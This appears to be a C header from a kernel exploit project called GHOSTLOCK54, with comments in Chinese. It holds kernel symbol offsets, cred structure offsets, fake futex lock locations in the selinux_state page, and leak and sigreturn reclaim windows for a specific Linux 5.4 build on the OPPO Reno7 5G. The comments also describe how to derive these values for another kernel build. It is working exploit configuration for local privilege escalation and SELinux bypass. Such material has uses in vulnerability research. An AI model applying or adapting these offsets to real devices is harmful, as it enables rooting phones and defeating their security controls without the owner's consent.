/* kernel_offsets.h - 所有随内核构建变化的偏移（唯一需要随内核修改的文件）
 *
 * 目标内核: 5.4.254-qgki-gaa96eae94d32 (OPPO Reno7 5G / PFJM10 / sm7325)
 * 换内核（同 5.4.x、不同 hash）时只改本文件。
 *
 * 推导方法:
 *   1. boot.img -> unpack_bootimg 取出 kernel（ARM64 Image）
 *   2. vmlinux-to-elf / kallsyms_finder 恢复符号，得到 vmlinux.elf
 *   3. 符号偏移 = nm 地址 - LINK_TEXT
 *   4. 结构体偏移用反汇编具体函数确认（如 get_task_cred / getuid）
 *   5. leak 窗口: 反汇编 task_state / futex_wait_requeue_pi / sel_read_enforce，
 *      窗口是相对函数起始的指令偏移
 *   6. futex fake lock 窗口: selinux_state 所在页内未被使用的偏移
 */
#ifndef GHOSTLOCK54_KERNEL_OFFSETS_RENO7_H
#define GHOSTLOCK54_KERNEL_OFFSETS_RENO7_H

#include <stdint.h>

/* ---------------- 1. 目标内核标识 ---------------- */
#define KERNEL_VERSION_STR "5.4.254-qgki-gaa96eae94d32"

/* ---------------- 2. 链接地址 / KASLR ---------------- */
#define LINK_TEXT              UINT64_C(0xffffffc010080000)
#define TEXT_BASE_ALIGN_MASK   UINT64_C(0x1fffff)  /* text base 对齐掩码 */
#define TEXT_BASE_OFFSET       UINT64_C(0x80000)   /* text base 修正偏移 */

/* ---------------- 3. 符号偏移（相对 _text） ---------------- */
#define OFF_INIT_TASK              UINT64_C(0x2ca2800)  /* init_task */
#define OFF_INIT_CRED              UINT64_C(0x2caf850)  /* init_cred */
#define OFF_SELINUX_STATE          UINT64_C(0x2f07000)  /* selinux_state */
#define OFF_LOG_BUF                UINT64_C(0x2f1e0b4)  /* __log_buf */
#define OFF_TASK_STATE             UINT64_C(0x593324)   /* task_state (函数) */
#define OFF_FUTEX_WAIT_REQUEUE_PI  UINT64_C(0x358d64)   /* futex_wait_requeue_pi */
#define OFF_SEL_READ_ENFORCE       UINT64_C(0x70ccec)   /* sel_read_enforce$hash */
#define OFF_KALLSYMS_LOOKUP_NAME   UINT64_C(0x368354)   /* kallsyms_lookup_name */

/* ---------------- 4. 结构体偏移 ---------------- */
#define TASK_REAL_CRED_OFF         UINT64_C(0x800)  /* task_struct->real_cred */
#define TASK_CRED_OFF              UINT64_C(0x808)  /* task_struct->cred */
#define CRED_UID_OFF               UINT64_C(0x04)   /* cred->uid */
#define LOG_BUF_ALIGN_MASK         UINT64_C(0xffff) /* __log_buf 页对齐掩码 */

/* selinux_state 页内用于伪造结构的偏移（必须是页内未使用区域） */
#define SELINUX_GHOST_TASK_OFF     UINT64_C(0x20)   /* 伪造 task 指针位置 */
#define SELINUX_FAKE_LOCK_OFF      UINT64_C(0xa00)  /* 首个 fake lock 位置 */

/* ---------------- 5. futex fake lock 窗口（selinux_state + N） ---------------- */
#define FUTEX_FAKE_LOCK_WINDOWS { \
    0xa80, 0xb00, 0xb80, 0xc00, 0xc80, \
    0xd00, 0xd80, 0xe00, 0xe80, 0xf00, \
}

/* ---------------- 6. leak 代码窗口（相对函数起始） ---------------- */
#define LEAK_TASK_WIN_END          UINT64_C(0x720)
#define LEAK_TASK_REG_SPLIT        UINT64_C(0x24)
#define LEAK_CRED_WIN_START        UINT64_C(0x94)
#define LEAK_CRED_WIN_END          UINT64_C(0x350)
#define LEAK_WAITER_WIN_START      UINT64_C(0x80)
#define LEAK_WAITER_WIN_END        UINT64_C(0x380)
#define LEAK_WAITER_SP_OFF         UINT64_C(0x230)
#define LEAK_SELINUX_WIN_START     UINT64_C(0x54)
#define LEAK_SELINUX_WIN_END       UINT64_C(0x5c)
#define LEAK_PAGE_MASK             UINT64_C(0xfff)

/* ---------------- 7. waiter 栈偏移 ---------------- */
#define WAITER_FROM_SYSCALL_SP     UINT64_C(0x1d8)

/* ---------------- 8. sigreturn -> waiter reclaim offset ---------------- */
#define SIGRETURN_STAMP_OFF        UINT64_C(0x108)

#endif /* GHOSTLOCK54_KERNEL_OFFSETS_RENO7_H */
